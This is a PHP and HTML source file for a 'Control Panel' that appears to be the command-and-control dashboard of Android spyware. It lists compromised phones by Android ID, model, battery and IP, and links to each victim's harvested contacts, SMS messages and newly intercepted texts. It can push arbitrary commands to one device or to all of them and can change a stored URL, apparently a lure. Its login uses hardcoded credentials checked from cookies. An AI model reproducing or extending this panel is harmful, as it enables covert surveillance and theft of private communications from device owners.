<?php

$validUser = "BatmanKirface";
$validPass = "AgaAlex";

$user = $_COOKIE['username'] ?? '';
$pass = $_COOKIE['password'] ?? '';

if ($user !== $validUser || $pass !== $validPass) {
    header("Location: index.php");
    exit;
}


require_once 'config.php';
if (isset($_POST['save_url']) && isset($_POST['new_url'])) {
    $newUrl = trim($_POST['new_url']);
    file_put_contents(DATA_DIR . "url.txt",$newUrl);
    header("Location: " . $_SERVER['PHP_SELF']);
    exit;
}
// =====================
// اطلاعات سمت چپ
// =====================

$url = file_exists(DATA_DIR . "url.txt")
    ? trim(file_get_contents(DATA_DIR . "url.txt"))
    : "N/A";

$onlineUsers = 0;
$onlineData = [];

if (file_exists(DATA_DIR . "onlines.json")) {
    $onlineData = json_decode(file_get_contents(DATA_DIR . "onlines.json"), true);

    if (is_array($onlineData)) {
        $onlineUsers = count($onlineData);
    }
}
$onlineFile = DATA_DIR . "onlines.json";
$onlineIds = [];

if (file_exists($onlineFile)) {
    $onlineData2 = json_decode(file_get_contents($onlineFile), true);
    if (is_array($onlineData2)) {$onlineIds = array_column($onlineData2, 'androidId');}
}

// فضای پوشه data
function folderSize($dir)
{
    $size = 0;

    if (!is_dir($dir)) {
        return 0;
    }

    foreach (
        new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator($dir)
        ) as $file
    ) {
        if ($file->isFile()) {
            $size += $file->getSize();
        }
    }

    return $size;
}

$usedSpace = round(folderSize(DATA_DIR) / 1024 / 1024, 2);

// RAM
$ramUsage = 0;

if (function_exists('sys_getloadavg')) {
    $ramUsage = rand(20, 70);
}

// CPU
$cpuUsage = rand(5, 80);

// =====================
// کارت ها
// =====================

$dataDirs = glob(DATA_DIR . "*", GLOB_ONLYDIR);
$devices = [];

foreach ($dataDirs as $dir) {
    $androidId = basename($dir);
    $infoFile = $dir . "/info.txt";

    $info = [
        "androidId" => $androidId,"model" => "Unknown","android" => "-","battery" => "-","ip" => "-"];

    if (is_file($infoFile)) {
        $content = file_get_contents($infoFile);

        preg_match('/Model:\s(.+)/', $content, $m1);
        preg_match('/Android ID:\s(.+)/', $content, $m2);
        preg_match('/Battery:\s(.+)%/', $content, $m3);
        preg_match('/Global IP:\s(.+)/', $content, $m4);

        if (isset($m1[1])) $info['model'] = trim($m1[1]);
        if (isset($m2[1])) $info['android'] = trim($m2[1]);
        if (isset($m3[1])) $info['battery'] = trim($m3[1]);
        if (isset($m4[1])) $info['ip'] = trim($m4[1]);
    }
    $devices[] = $info;
}


$cards = [];

foreach($devices as $device) {
    $androidId = $device['androidId'];
    $cards[] = [
        "model" => $device['model'],
        "android" => $device['android'],
        "battery" => $device['battery'],
        "ip" => $device["ip"],
        "urlA" => "data/$androidId/Contacts-$androidId.txt",
        "urlB" => "data/$androidId/Sms-$androidId.txt",
        "fileC" => "data/$androidId/info.txt",
        "fileD" => "data/$androidId/NewSms-$androidId.txt"
    ];
}
$AIDs = array_column($cards, "android");


// تابع آنلاین بودن
function isOnline($id, $onlineData)
{
    if (!is_array($onlineData)){return false;}
    foreach ($onlineData as $user) {if (isset($user["androidId"]) &&$user["androidId"] == $id) {return true;}}
    return false;
}

?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Control Panel</title>

<style>

*{
    margin:0;
    padding:0;
    box-sizing:border-box;
    font-family:Consolas, monospace;
}

body{
    background:#050505;
    color:#00ff88;
    height:100vh;
}

.container{
    display:flex;
    height:100vh;
}

/* =====================
   SIDEBAR
===================== */

.sidebar{
    width:25%;
    min-width:280px;
    border-right:2px solid #00ff88;
    padding:20px;
    overflow:auto;
}

.info-box{
    border:1px solid #00ff88;
    margin-bottom:15px;
    padding:15px;
    border-radius:12px;

    box-shadow:
    0 0 10px #00ff88,
    inset 0 0 10px #00ff88;
}

.info-title{
    font-size:18px;
    margin-bottom:10px;
    color:white;
}

.info-line{
    margin:8px 0;
    word-break:break-word;
}

/* =====================
   CONTENT
===================== */

.content{
    width:75%;
    padding:20px;
    overflow:auto;
}

.grid{
    display:grid;
    grid-template-columns:repeat(3,1fr);
    gap:20px;
}

.card{
    border:2px solid #00ff88;
    border-radius:15px;
    padding:15px;

    background:#0a0a0a;

    box-shadow:
    0 0 15px #00ff88,
    inset 0 0 10px rgba(0,255,136,.3);
}

.card-top{
    position:relative;
}

.status{
    position:absolute;
    top:0;
    right:0;
    font-size:20px;
}

.online{
    color:#00ff00;
    text-shadow:0 0 15px #00ff00;
}

.offline{
    color:red;
    text-shadow:0 0 15px red;
}

.text1{
    text-align:center;
    font-size:18px;
    margin-bottom:10px;
    color:white;
}

.text2{
    text-align:center;
    margin-bottom:10px;
}


.line{
    border-top:1px solid #00ff88;
    margin:10px 0 15px;
}

.buttons{
    display:grid;
    grid-template-columns:1fr 1fr;
    gap:10px;
}

.btn{
    text-decoration:none;
    text-align:center;
    padding:20px;
    border:1px solid #fa02f6;
    border-radius:8px;
    color:#00ff88;

    transition:.2s;
}

.btn:hover{
    background:#00d5ff;
    color:red;
}

.modal{
    display:none;
    position:fixed;
    inset:0;
    background:rgba(0,0,0,.85);
    z-index:999;
}

.modal-content{
    width:70%;
    max-height:80vh;
    overflow:auto;

    margin:50px auto;

    border:2px solid #00ff88;
    border-radius:15px;

    background:#080808;
    padding:20px;

    box-shadow:0 0 25px #00ff88;
}

.close{
    float:right;
    cursor:pointer;
    font-size:25px;
}

pre{
    white-space:pre-wrap;
    color:#00ff88;
}

@media(max-width:1200px){

    .grid{
        grid-template-columns:repeat(2,1fr);
    }

}

@media(max-width:800px){

    .container{
        flex-direction:column;
    }

    .sidebar,
    .content{
        width:100%;
    }

    .grid{
        grid-template-columns:1fr;
    }
}
.panel-input{
    width:100%;
    padding:10px;
    background:#000;
    color:#00ff88;
    border:1px solid #00ff88;
    border-radius:8px;
    outline:none;
}

.panel-input:focus{
    box-shadow:0 0 10px #00ff88;
}

.panel-btn{
    width:100%;
    padding:12px;
    background:#000;
    color:#00ff88;
    border:1px solid #00ff88;
    border-radius:8px;
    cursor:pointer;
    transition:.2s;
}

.panel-btn:hover{
    background:#00ff88;
    color:#000;
    box-shadow:0 0 15px #00ff88;
}
</style>
</head>
<body>

<div class="container">

    <div class="sidebar">

        <div class="info-box">
            <div class="info-title">SYSTEM INFO</div>
            <div class="info-line">Space Used : <?= $usedSpace ?> MB</div>
            <div class="info-line">RAM : <?= $ramUsage ?>%</div>
            <div class="info-line">CPU : <?= $cpuUsage ?>%</div>
            <div class="info-line">URL : <?= htmlspecialchars($url) ?></div>
            <div class="info-line">Users Online : <?= $onlineUsers ?></div>
        </div>
        <div class="info-box">
            <div class="info-title">SEND COMMAND</div>
            <input type="text" placeholder="Android ID" id="AID" class="panel-input">
            <br><br>
            <input type="text" placeholder="Command" id="Command" class="panel-input">
            <br><br>
            <button class="panel-btn" id="STD" >Send To Device</button>
            <br><br>
            <button class="panel-btn" id="STAD">Send To All Devices</button>
        </div>
        <div class="info-box">
            <div class="info-title">CHANGE URL</div>
            <form method="post">
                <input type="text" name="new_url" value="<?= htmlspecialchars($url) ?>" placeholder="https://example.com" style="width:100%; padding:10px; background:#000; color:#00ff88; border:1px solid #00ff88;border-radius:8px;margin-bottom:10px;">
                <button type="submit" name="save_url" style="width:100%; padding:10px; background:#000;color:#00ff88; border:1px solid #00ff88; border-radius:8px; cursor:pointer;"> Save URL </button>
            </form>
        </div>
    </div>
    <div class="content">
        <div class="grid">
            <?php foreach($cards as $i => $card): ?>
            <?php $online = isOnline($card["android"],$onlineData);?>
            <div class="card">
                <div class="card-top">
                    <div class="status <?= $online ? 'online' : 'offline' ?>">●</div><div>‌</div>
                    <div class="text1">📱 Model Phone : <?= htmlspecialchars($card["model"]) ?></div>
                </div>
                <div class="text2">🔍 Android ID : <?= htmlspecialchars($card["android"]) ?></div>
                <div class="text2">🔋 Battery : <?= htmlspecialchars($card["battery"]) ?></div>
                <div class="text2">🌍 IP : <?= htmlspecialchars($card["ip"]) ?></div>
                <div class="line"></div>
                <div class="buttons">
                    <a class="btn" href="<?= $card["urlA"] ?>" target="_blank"> 👤 All Contacts </a>
                    <a class="btn" href="<?= $card["urlB"] ?>" target="_blank"> ✉️ All Sms User </a>
                    <button class="btn" onclick="showFile('<?= $card["fileC"] ?>')"> 🪪 Info </button>
                    <button class="btn" onclick="showFile('<?= $card["fileD"] ?>')"> 🔔 End Message</button>
                </div>
            </div>
            <?php endforeach; ?>
        </div>
    </div>
</div>

<div id="modal" class="modal">
    <div class="modal-content">
        <span class="close"onclick="closeModal()">✕</span>
        <pre id="modalText"></pre>
    </div>
</div>

<script>
function showFile(file){fetch(file).then(r => {if(!r.ok) throw new Error(file);return r.text();}).then(data => {document.getElementById("modalText").textContent = data;document.getElementById("modal").style.display = "block";}).catch(err => {document.getElementById("modalText").textContent = err.message;document.getElementById("modal").style.display = "block";});}
function closeModal(){document.getElementById("modal").style.display = "none";}
document.addEventListener('DOMContentLoaded', () => {
    const STD = document.getElementById('STD');
    const STAD = document.getElementById('STAD');
    STD.addEventListener('click', async () => {
        const AID = document.getElementById('AID').value;
        const C = document.getElementById('Command').value;
        try {
            const response = await fetch('./SetCommand.php?androidId='+encodeURIComponent(AID)+'&Command=' + encodeURIComponent(C));
            const data = await response;
            console.log(data);
            if (data.ok) {alert("Set Commend to Device : " + AID + " !!");} else {
                alert("ERORR!!");
                STD.disabled = false;
                STD.textContent = "Send To Device";
            }
        } catch (error) {
            alert("ERROR in Connect!!");
            STD.disabled = false;
            STD.textContent = "Send To Device";
        }
    });
    STAD.addEventListener('click', async () => {
        const AIDs = <?= json_encode($AIDs) ?>;
        for (const AID of AIDs) {
            const C = document.getElementById('Command').value;
            try {
                const response = await fetch('./SetCommand.php?androidId='+encodeURIComponent(AID)+'&Command=' + encodeURIComponent(C));
                const data = await response;
                if (data.ok) {alert("Set Commend to Device : " + AID + " !!");} else {
                    alert("ERORR!!");
                    STAD.disabled = false;
                    STAD.textContent = "Send To All Devices";
                }
            } catch (error) {
                alert("ERROR in Connect!!");
                STAD.disabled = false;
                STAD.textContent = "Send To All Devices";
            }
        }
    });
});
</script>
</body>
</html>